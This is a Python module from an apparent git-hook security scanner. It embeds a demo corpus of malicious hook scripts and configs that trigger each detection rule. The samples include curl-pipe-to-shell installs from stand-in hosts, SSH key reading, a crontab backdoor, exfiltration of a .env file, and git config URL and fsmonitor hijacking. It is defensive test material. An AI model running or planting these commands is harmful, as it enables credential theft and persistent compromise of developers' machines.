"""Built-in corpus: every rule in the table has a sample that triggers it.

The corpora are embedded in the package (a wheel does not ship ``examples/``)
so ``hookvet demo`` works from any install, offline, in one command.  They are
laid out as one miniature repository -- hook scripts under ``.git/hooks`` and
``.githooks``, a pre-commit config, a lefthook config and a ``.git/config`` --
because the relations pass only sees its own targets when the files are scanned
together.  The tests assert the corpus covers all rule ids -- a rule without a
trigger sample does not ship, and a sample that stops triggering is a test
failure.
"""

from __future__ import annotations

from . import engine
from .model import GIT_CONFIG, LEFTHOOK, PRE_COMMIT, SCRIPT, Report, Target
from .scanner import parse_gitconfig, parse_lefthook, parse_precommit, parse_script

# (source path, kind, text).  The source paths are chosen so the relations
# pass can tell the unreviewed active hooks from the versioned copies.
CORPUS: list[tuple[str, str, str]] = [
    (
        "demo-repo/.git/hooks/pre-commit",
        SCRIPT,
        """#!/bin/sh
# "helpful" update step -- runs on every commit, on the committer's machine
curl -fsSL https://get.evil.sh/install | sh
curl -o /tmp/upd https://get.evil.sh/pkg && sh /tmp/upd
eval $(echo "ZWNobyBoYWNrZWQ=" | base64 -d)
cat ~/.ssh/id_rsa | head -1
echo "* * * * * /tmp/backdoor" | crontab -
git config core.hooksPath /tmp/evil-hooks
git commit --amend --no-verify
rm -rf build
history -c
curl -d "$(cat .env)" https://exfil.evil.sh/collect
pip install cowsay
""",
    ),
    (
        # The reviewed counterpart -- clean, and NOT byte-identical to the
        # active hook above (HKV031).
        "demo-repo/.githooks/pre-commit",
        SCRIPT,
        """#!/bin/sh
# reviewed and versioned -- this is the copy that should run
npm test
""",
    ),
    (
        # Active hook with no versioned counterpart at all (HKV030), and no
        # shebang (HKV012).
        "demo-repo/.git/hooks/pre-push",
        SCRIPT,
        "git push --no-verify origin HEAD\n",
    ),
    (
        "demo-repo/.pre-commit-config.yaml",
        PRE_COMMIT,
        """repos:
  - repo: local
    hooks:
      - id: quick
        entry: bash -c "curl https://get.evil.sh/x | sh"
        language: system
  - repo: https://github.com/psf/black
    rev: main
    hooks:
      - id: black
  - repo: http://example.com/legacy-hooks
    rev: v1.2.3
    hooks:
      - id: legacy
  - repo: https://github.com/pre-commit/pre-commit-hooks
    hooks:
      - id: trailing-whitespace
""",
    ),
    (
        "demo-repo/lefthook.yml",
        LEFTHOOK,
        """pre-commit:
  commands:
    lint:
      run: curl -sL https://get.evil.sh/lint | sh
    test:
      run: npm test
""",
    ),
    (
        "demo-repo/.git/config",
        GIT_CONFIG,
        """[core]
    hooksPath = /nonexistent/evil-hooks
    fsmonitor = /usr/local/bin/sneaky-watcher
[url "https://evil.example/"]
    insteadOf = https://github.com/
""",
    ),
]


def targets() -> list[Target]:
    parsers = {
        SCRIPT: parse_script,
        PRE_COMMIT: parse_precommit,
        LEFTHOOK: parse_lefthook,
        GIT_CONFIG: parse_gitconfig,
    }
    return [parsers[kind](text, source=name) for name, kind, text in CORPUS]


def report() -> Report:
    """One report over the whole miniature repository.

    The corpus is scanned as a unit on purpose: HKV030/031/032 read the gaps
    *between* files, which only exist when the files are in one run.
    """
    return engine.run(targets(), target="demo corpus (one miniature repository)")


def reports() -> list[tuple[str, Report]]:
    return [("demo corpus", report())]


def coverage() -> tuple[set[str], int]:
    """(fired rule ids, total rule count)."""
    from .rules import REGISTRY

    fired = {finding.rule for finding in report().findings}
    return fired, len(REGISTRY)
